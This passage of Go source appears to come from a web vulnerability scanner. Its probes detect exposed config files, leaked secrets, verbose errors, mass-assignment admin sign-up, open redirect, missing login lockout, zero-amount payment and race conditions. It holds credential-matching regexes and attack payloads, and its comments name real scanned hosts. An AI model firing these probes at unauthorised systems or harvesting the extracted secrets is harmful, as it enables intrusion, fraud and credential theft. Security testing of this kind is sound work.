		// 这里必须用比 isFrontendHTML 更宽的口径：后者要求页面同时含 <script，
		// 会漏掉「Site Under Constructions」这类不带脚本的占位页——生产上
		// 47.244.18.211/config.json 就是这么被误报成「配置文件暴露」的。
		if isHTMLDocument(resp) {
			continue
		}
		if strings.Contains(p, ".env") && regexp.MustCompile(`(?i)(DB_|DATABASE_|APP_|SECRET_|API_KEY|PASSWORD=|MYSQL_)`).MatchString(rb) {
			detail := "备份/配置文件暴露，未授权可读。"
			if m := regexp.MustCompile(`(?i)(DB_PASS(?:WORD)?\s*=\s*["']?([^"'\s]+))`).FindStringSubmatch(rb); len(m) > 1 {
				detail += " 数据库密码：" + m[1] + "。"
			}
			if m := regexp.MustCompile(`(?i)(API_KEY\s*=\s*["']?([^"'\s]+))`).FindStringSubmatch(rb); len(m) > 1 {
				detail += " API Key：" + m[1] + "。"
			}
			out = append(out, LogicFinding{
				Kind: LogicBackupFile, URL: u, Method: "GET",
				Title:    "配置文件暴露（.env）",
				Detail:   detail,
				Severity: "critical", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
			})
			break
		}
		// 配置项必须以赋值/键值形式出现。原正则用裸词 (datasource|jdbc|connection|
		// password|host|port|username)，其中 `port` 会命中 HTML 里的 `viewport`、
		// `report`、`support`，`host` 会命中 `localhost` 之外的任意包含——生产上
		// 一个占位页就靠 <meta name="viewport"> 命中了「配置文件暴露」。
		// 只有出现真实凭据/连接串才算敏感配置泄露；
		// SERVER_IP / SERVER_PORT / SOCKET_PORT / PATH 这类前端连接地址无实际危害。
		if strings.Contains(p, "config") && regexp.MustCompile(`(?is)(jdbc:[a-z0-9]+://|connectionString\s*=|(?:(?:db|database|mysql|redis|mongo|smtp|mail|jwt|api|auth|session|admin)[_-]?)?(?:password|passwd|secret|api[_-]?key|access[_-]?key|private[_-]?key|token)\s*[:=]\s*["']?[A-Za-z0-9_\-./+@#!*%$^]{4,})`).MatchString(rb) {
			out = append(out, LogicFinding{
				Kind: LogicBackupFile, URL: u, Method: "GET",
				Title:    "配置文件暴露",
				Detail:   "配置文件（config.json/application.yml 等）暴露，泄露数据库连接/密钥/内部地址等敏感配置。",
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
			})
			break
		}
		// 备份/压缩包：必须从响应体证明「这真的是个备份」，不能只看路径里带 backup。
		// 生产上 3 条 critical 全是误报——响应分别是登录超时 JSON、蜜罐回显的
		// 请求 URL、以及「给定关键字不在字典中」的错误信封。
		if strings.Contains(p, "backup") || strings.Contains(p, "db.sql") || strings.Contains(p, "dump") ||
			strings.HasSuffix(p, ".zip") || strings.HasSuffix(p, ".tar.gz") ||
			strings.HasSuffix(p, ".bak") || strings.HasSuffix(p, ".swp") || strings.HasSuffix(p, ".old") {
			title, detail, ok := looksLikeBackupArtifact(resp, rb, u)
			if ok {
				out = append(out, LogicFinding{
					Kind: LogicBackupFile, URL: u, Method: "GET",
					Title:    title,
					Detail:   detail,
					Severity: "critical", StatusCode: resp.StatusCode,
					Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
				})
				break
			}
		}
	}
	return out
}

// ---- 错误页信息泄露 ----
// 只有真实堆栈/源码行号/SQL 错误才算；单纯引用了一个 .js 静态资源不算
// （jinfencopper.com 的「系统发生错误」页引用了 /static/js/... 就被误报）。
var reErrorPageEvidence = regexp.MustCompile(`(?i)(stack trace|traceback \(most recent call last\)|at [a-zA-Z_$][\w$]*\.[a-zA-Z_$][\w$]*\([\w.$]+\.java:\d+\)|line \d+, in |(?:/[\w./-]+\.(?:java|py|php|class|go|rb|js)):\d+|SQLSTATE\[|ORA-\d{5}|You have an error in your SQL syntax|\bSQL:\s*(?:SELECT|INSERT|UPDATE|DELETE)|\bSELECT\s.+\s+FROM\s)`)

func ProbeErrorPage(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	paths := []string{"/api/", "/api/nonexistent", "/nonexistent", "/error", "/api/error"}
	for _, p := range paths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		resp := client.Do(ctx, DeepRequest{Method: "POST", URL: u, Body: "{invalid json", BodyType: "json", Timeout: opts.Timeout})
		rb := decodeUnicode(resp.Body)
		if (resp.StatusCode == 500 || resp.StatusCode == 200) && !isFrontendHTML(resp) {
			if reErrorPageEvidence.MatchString(rb) {
				detail := "错误页泄露详细信息（堆栈/路径/SQL）。"
				if m := regexp.MustCompile(`(?i)(\/[\w\/]+\.(java|py|php|class|js):\d+)`).FindString(rb); m != "" {
					detail += " 内部路径：" + m + "。"
				}
				if m := regexp.MustCompile(`(?i)(SQLSTATE|ORA-\d{5}|SQL:|SHOW COLUMNS|SELECT .* FROM)`).FindString(rb); m != "" {
					detail += " 数据库错误：" + m + "。"
				}
				out = append(out, LogicFinding{
					Kind: LogicErrorPage, URL: u, Method: "POST",
					Title:    "错误页详细信息泄露",
					Detail:   detail,
					Severity: "medium", StatusCode: resp.StatusCode,
					Request: formatLogicRequest(DeepRequest{Method: "POST", URL: u, Body: "{invalid json", BodyType: "json"}), Response: formatLogicResponse(resp),
				})
				break
			}
		}
	}
	return out
}

// ---- JS 中硬编码密钥/凭据 ----
var reJSSecret = regexp.MustCompile(`(?i)(api[_-]?key\s*[:=]\s*["'][a-z0-9]{16,}["']|secret\s*[:=]\s*["'][^"']{8,}["']|password\s*[:=]\s*["'][^"']{4,}["']|token\s*[:=]\s*["'][a-z0-9._-]{20,}["']|AKIA[0-9A-Z]{16}|sk_live_[a-z0-9]{20,})`)

// reJSSecretWithBoundary 匹配前端硬编码凭据，但跳过埋在 base64/密文字符流里的巧合命中。
// 生产上 39.108.60.98/static/js/app.js 命中 AKIARNBJOgLWsAbUEMeg，前后都是连续 base64
// 字符，是密文里碰巧出现的 "AKIA" 序列，不是真实 AccessKey。
func reJSSecretWithBoundary(rb string) bool {
	if rb == "" || len(rb) > 8<<20 {
		return false
	}
	for _, loc := range reJSSecret.FindAllStringIndex(rb, 8) {
		if jsSecretInsideCipherText(rb, loc[0], loc[1]) {
			continue
		}
		return true
	}
	return false
}

func jsSecretInsideCipherText(s string, start, end int) bool {
	b64 := func(b byte) bool {
		return (b >= 'a' && b <= 'z') || (b >= 'A' && b <= 'Z') || (b >= '0' && b <= '9') || b == '+' || b == '/' || b == '='
	}
	left := 0
	for i := start - 1; i >= 0 && b64(s[i]); i-- {
		left++
		if left >= 8 {
			break
		}
	}
	right := 0
	for i := end; i < len(s) && b64(s[i]); i++ {
		right++
		if right >= 8 {
			break
		}
	}
	return left >= 8 && right >= 8
}

func ProbeJSKey(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	jsPaths := []string{"/static/js/app.js", "/js/app.js", "/static/main.js", "/assets/app.js", "/app.js", "/main.js"}
	for _, p := range jsPaths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		if resp.StatusCode != 200 || isFrontendHTML(resp) {
			continue
		}
		rb := decodeUnicode(resp.Body)
		if reJSSecretWithBoundary(rb) {
			detail := "前端 JS 中硬编码密钥/凭据，泄露 API Key/密码/Token。"
			if m := regexp.MustCompile(`(?i)(api[_-]?key\s*[:=]\s*["']([a-z0-9]{16,})["'])`).FindStringSubmatch(rb); len(m) > 1 {
				detail += " API Key：" + m[1] + "。"
			}
			if m := regexp.MustCompile(`(?i)(password\s*[:=]\s*["']([^"']{4,})["'])`).FindStringSubmatch(rb); len(m) > 1 {
				detail += " 密码：" + m[1] + "。"
			}
			if m := regexp.MustCompile(`(?i)(token\s*[:=]\s*["']([a-z0-9._-]{20,})["'])`).FindStringSubmatch(rb); len(m) > 1 {
				detail += " Token：" + m[1] + "。"
			}
			out = append(out, LogicFinding{
				Kind: LogicJSKey, URL: u, Method: "GET",
				Title:    "JS 中硬编码密钥/凭据",
				Detail:   detail,
				Severity: "high", StatusCode: resp.StatusCode,
				Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
			})
			break
		}
	}
	return out
}

// ---- 批量赋值（注册/改资料提权 role=admin）----
func ProbeMassAssignment(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	regPaths := []string{"/api/auth/register", "/api/register", "/register", "/api/user/register", "/api/account/register", "/signup"}
	for _, p := range regPaths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		body := `{"username":"jw_probe_massassign","password":"JwProbe@2024!","email":"jw_probe@test.com","role":"admin","isAdmin":true,"type":"admin"}`
		resp := client.Do(ctx, DeepRequest{Method: "POST", URL: u, Body: body, BodyType: "json", Timeout: opts.Timeout})
		rb := decodeUnicode(resp.Body)
		if resp.StatusCode == 200 || resp.StatusCode == 201 {
			if !reAuthFailure.MatchString(rb) && !reServerFailure.MatchString(rb) {
				if regexp.MustCompile(`(?i)("success"\s*:\s*true|"code"\s*:\s*(0|200)|"status"\s*:\s*(0|200)|注册成功|创建成功|"id"\s*:)`).MatchString(rb) {
					// 只看「创建成功」不够：多数框架会静默丢弃未知字段，
					// 响应 `{"id":"...","email":"...","name":"..."}` 只证明注册可用，
					// 完全没证明 role=admin 被接受。生产上 www.zgyun.com.cn:3000
					// 就是这样被误报成 critical 的。
					// 必须响应回显提权字段且值是管理员语义，才算提权成立。
					if !massAssignEscalationProven(rb) {
						continue
					}
					out = append(out, LogicFinding{
						Kind: LogicMassAssign, URL: u, Method: "POST",
						Title:    "批量赋值提权（注册接口 role=admin）",
						Detail:   "注册接口接受 role=admin 等提权参数，且响应回显了提权后的身份字段，确认成功创建管理员账号。可注册管理员接管系统。",
						Severity: "critical", StatusCode: resp.StatusCode,
						Request: formatLogicRequest(DeepRequest{Method: "POST", URL: u, Body: body, BodyType: "json"}), Response: formatLogicResponse(resp),
					})
					break
				}
			}
		}
	}
	return out
}

// massAssignEscalationProven 判断响应是否**回显了提权后的身份**。
//
// 要求响应里出现提权字段（role / isAdmin / type / level / permission /
// authority / group）且值是管理员语义。仅仅回显 id/email/name 只说明
// 「账号创建成功」，不能证明 role=admin 被服务端接受。
func massAssignEscalationProven(body string) bool {
	if body == "" {
		return false
	}
	for _, m := range reEscalationField.FindAllStringSubmatch(body, -1) {
		if len(m) < 3 {
			continue
		}
		val := m[2]
		// 布尔真值直接算提权（isAdmin:true）
		if strings.EqualFold(strings.TrimSpace(val), "true") {
			return true
		}
		if reAdminSemantic.MatchString(val) {
			return true
		}
	}
	return false
}

// reEscalationField 匹配「提权字段 : 管理员语义值」。
// 覆盖布尔真值、字符串 admin/root/superuser、角色数组里的 admin。
var reEscalationField = regexp.MustCompile(`(?i)"(role|roles|isAdmin|is_admin|admin|type|userType|user_type|level|permission|authority|authorities|group|groups)"\s*:\s*(\[[^\]]*\]|"[^"]*"|true|false|[0-9]+)`)

// 值侧再判一次管理员语义
var reAdminSemantic = regexp.MustCompile(`(?i)(admin|root|superuser|super_user|manager|owner|administrator)`)

// ---- 开放重定向 ----
//
// 判定口径（修正前是误报）：原实现只要 Location 里正则匹配到 evil-attacker 就报。
// 但「/api/redirecthttps:/evil-attacker.example」这种是 payload 被拼进了**路径**，
// Location 仍是同站相对路径，浏览器不会跳出去——生产上 16 条 open_redirect
// 里有这类样本，它不是开放重定向。
//
// 真正的开放重定向要求 Location 指向**外部主机**：绝对 URL 的 host 是我们控制的
// 域名，或协议相对 URL（//host）——后者浏览器同样会当成外部跳转。相对路径一律不认。
func ProbeOpenRedirect(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	const evilHost = "evil-attacker.example"
	for _, p := range []string{"/api/redirect", "/api/redirect?url=", "/redirect", "/redirect?url=", "/api/next", "/api/return", "/api/callback?url="} {
		if ctx.Err() != nil {
			break
		}
		u := origin + p + "https://" + evilHost
		resp := client.Do(ctx, DeepRequest{Method: "GET", URL: u, Timeout: opts.Timeout})
		if resp.StatusCode < 300 || resp.StatusCode >= 400 {
			continue
		}
		loc := strings.TrimSpace(resp.Headers.Get("Location"))
		if loc == "" {
			continue
		}
		if !locationPointsToHost(loc, evilHost) {
			continue
		}
		out = append(out, LogicFinding{
			Kind: LogicOpenRedirect, URL: u, Method: "GET",
			Title:    "开放重定向",
			Detail:   "端点接受外部 URL 参数并重定向到外部站点，可用于钓鱼/凭据窃取。Location: " + loc,
			Severity: "medium", StatusCode: resp.StatusCode,
			Request: formatLogicRequest(DeepRequest{Method: "GET", URL: u}), Response: formatLogicResponse(resp),
		})
		break
	}
	return out
}

// locationPointsToHost 判断重定向目标是否真的指向外部主机 wantHost。
//
// 只认两种形态：绝对 URL（scheme://host/...）且 host 命中；协议相对 URL（//host/...）。
// 相对路径（/api/redirecthttps:/evil-attacker.example）里即使出现了目标域名，
// 浏览器也不会跳出当前站点，不构成开放重定向。
func locationPointsToHost(loc, wantHost string) bool {
	loc = strings.TrimSpace(loc)
	if loc == "" {
		return false
	}
	// 协议相对：//host/path —— 浏览器按当前 scheme 补全后跳到 host。
	if strings.HasPrefix(loc, "//") {
		u, err := url.Parse("http:" + loc)
		if err != nil || u.Host == "" {
			return false
		}
		return strings.EqualFold(u.Hostname(), wantHost)
	}
	u, err := url.Parse(loc)
	if err != nil {
		return false
	}
	// 相对路径（含 /path、path、?query）一律不认：host 为空，浏览器留在本站。
	if u.Host == "" {
		return false
	}
	return strings.EqualFold(u.Hostname(), wantHost)
}

// ---- 账号锁定缺失（无限爆破）----
func ProbeLockoutBypass(ctx context.Context, client *DeepClient, loginURL string, opts LogicOptions) (LogicFinding, bool) {
	if !logicAuthPath.MatchString(loginURL) {
		return LogicFinding{}, false
	}
	locked := false
	for i := 0; i < 5; i++ {
		if ctx.Err() != nil {
			break
		}
		body := "username=jw_probe_lockout&password=wrong_password_" + strconv.Itoa(i)
		resp := client.Do(ctx, DeepRequest{Method: "POST", URL: loginURL, Body: body, BodyType: "form", Timeout: opts.Timeout})
		rb := decodeUnicode(resp.Body)
		if reAuthFailure.MatchString(rb) || reServerFailure.MatchString(rb) {
			continue
		}
		if regexp.MustCompile(`(?i)(账号锁定|账户锁定|密码错误次数过多|account locked|too many attempts|locked|suspend|freeze|blocked|尝试次数超限|已被锁定|锁定)`).MatchString(rb) {
			locked = true
			break
		}
	}
	if !locked {
		return LogicFinding{
			Kind: LogicLockoutBypass, URL: loginURL, Method: "POST",
			Title:    "账号锁定缺失（无限爆破）",
			Detail:   "登录接口连续 5 次错误密码无锁定提示，存在无限暴力破解风险。配合弱口令字典可直接爆破密码。",
			Severity: "high", StatusCode: 200,
			Request: formatLogicRequest(DeepRequest{Method: "POST", URL: loginURL, Body: "username=jw_probe_lockout&password=wrong", BodyType: "form"}),
		}, true
	}
	return LogicFinding{}, false
}

// ---- 支付逻辑绕过 ----
func ProbePaymentLogic(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	payPaths := []string{"/api/pay", "/api/payment", "/api/order/pay", "/api/checkout", "/pay", "/api/charge", "/api/transaction"}
	for _, p := range payPaths {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		for _, amount := range []string{"0", "-1", "0.01"} {
			body := fmt.Sprintf(`{"amount":%s,"price":%s,"quantity":1,"total":%s}`, amount, amount, amount)
			resp := client.Do(ctx, DeepRequest{Method: "POST", URL: u, Body: body, BodyType: "json", Timeout: opts.Timeout})
			rb := decodeUnicode(resp.Body)
			if resp.StatusCode == 200 && !reAuthFailure.MatchString(rb) && !reServerFailure.MatchString(rb) {
				if regexp.MustCompile(`(?i)("success"\s*:\s*true|"code"\s*:\s*0|"status"\s*:\s*"success"|支付成功|订单成功|下单成功)`).MatchString(rb) {
					out = append(out, LogicFinding{
						Kind: LogicPaymentLogic, URL: u, Method: "POST",
						Title:    "支付逻辑绕过（金额=0）",
						Detail:   fmt.Sprintf("支付接口金额传 %s 仍返回成功，存在支付逻辑绕过。可零元购买。", amount),
						Severity: "critical", StatusCode: resp.StatusCode,
						Request: formatLogicRequest(DeepRequest{Method: "POST", URL: u, Body: body, BodyType: "json"}), Response: formatLogicResponse(resp),
					})
					return out
				}
			}
		}
	}
	return out
}

// ---- 并发竞态条件 ----
func ProbeRaceCondition(ctx context.Context, client *DeepClient, origin string, opts LogicOptions) []LogicFinding {
	out := []LogicFinding{}
	// 原实现无条件对 /api/balance、/api/coupon/use 等端点并发 POST
	// {"action":"consume","amount":1}，只要 5 个都返回 200 就报 critical：
	//   - 没有基线：端点本来就公开（甚至不存在、返回统一 200）也会报；
	//   - 没有验证状态真的变了：200 只说明请求被受理，不等于余额/库存被扣；
	//   - 会真的向生产目标发扣减请求，有副作用。
	//
	// 现在默认关闭，需要显式开启 AllowStatefulProbes；开启后仍要求三重证据：
	// 基线（无凭据）被拒 + 每个响应带明确成功标志 + 响应间出现不同的状态标识。
	if !opts.AllowStatefulProbes {
		return out
	}
	// 并发请求必须携带会话，否则「基线被拒」和「并发成功」是同一类请求，
	// 永远证明不了鉴权后的并发行为——原实现全程不带凭据，等于自己跟自己对拍。
	session, token := opts.HighPrivCookie, opts.HighPrivToken
	if session == "" && token == "" {
		session, token = opts.LowPrivCookie, opts.LowPrivToken
	}
	if session == "" && token == "" {
		return out // 拿不到会话就无法区分「鉴权通过」与「本来就公开」
	}
	const raceBody = `{"action":"consume","amount":1}`
	for _, p := range []string{"/api/balance", "/api/stock", "/api/coupon/use", "/api/points/redeem", "/api/limit"} {
		if ctx.Err() != nil {
			break
		}
		u := origin + p
		// 基线：不带凭据必须被拒绝，否则说明端点不需要鉴权，并发成功没有意义。
		base := client.Do(ctx, DeepRequest{Method: "POST", URL: u, Body: raceBody, BodyType: "json", Timeout: opts.Timeout})
		if !baselineExplicitlyDenies(base) {
			continue
		}
		var wg sync.WaitGroup
		results := make([]DeepResponse, 5)
		for i := 0; i < 5; i++ {
			wg.Add(1)
			go func(idx int) {
				defer wg.Done()
				req := DeepRequest{Method: "POST", URL: u, Body: raceBody, BodyType: "json", Timeout: opts.Timeout}
				applyLogicAuth(&req, session, token)
				results[idx] = client.Do(ctx, req)
			}(i)
		}
		wg.Wait()
		successCount := 0
		stateVals := map[string]string{}
		for _, r := range results {
			rb := decodeUnicode(r.Body)
			if r.StatusCode != 200 || reAuthFailure.MatchString(rb) || reServerFailure.MatchString(rb) {
				continue
			}
			// 只有明确成功标志才算这次扣减真的生效。
			if !reExplicitSuccess.MatchString(rb) && !reNonNullToken.MatchString(rb) {
				continue
			}
			successCount++
			// 记录状态标识（余额/订单号/流水号），用于证明各请求产生了独立状态变更。
			for _, m := range reStateValue.FindAllStringSubmatch(rb, -1) {
				if len(m) > 2 && !rePlaceholderValue.MatchString(m[2]) {
					stateVals[m[2]] = m[1]
				}
			}
		}
		// 5 个都成功，且至少出现两个不同的状态标识——说明并发请求各自落了一笔
		// 独立变更，而不是同一个响应被重复读了 5 次。
		if successCount < 5 || len(stateVals) < 2 {
			continue
		}
		names := make([]string, 0, len(stateVals))
		for v, k := range stateVals {
			names = append(names, k+"="+v)
		}
		out = append(out, LogicFinding{
			Kind: LogicRaceCondition, URL: u, Method: "POST",
			Title: "并发竞态条件（余额/库存超扣）",
			Detail: fmt.Sprintf(
				"端点要求鉴权（无凭据基线被拒绝），携带同一会话的 5 个并发扣减请求全部返回成功标志，且产生 %d 个不同的状态标识（%s），说明并发请求各自落了一笔独立变更，余额/库存/优惠券可能被超扣。注：这是间接证据，未比对扣减前后的余额差值，需人工确认。",
				len(stateVals), strings.Join(names, ", ")),
			Severity: "high", StatusCode: 200,
			Request: formatLogicRequest(DeepRequest{Method: "POST", URL: u, Body: raceBody, BodyType: "json"}),
		})
		break
	}
	return out
}
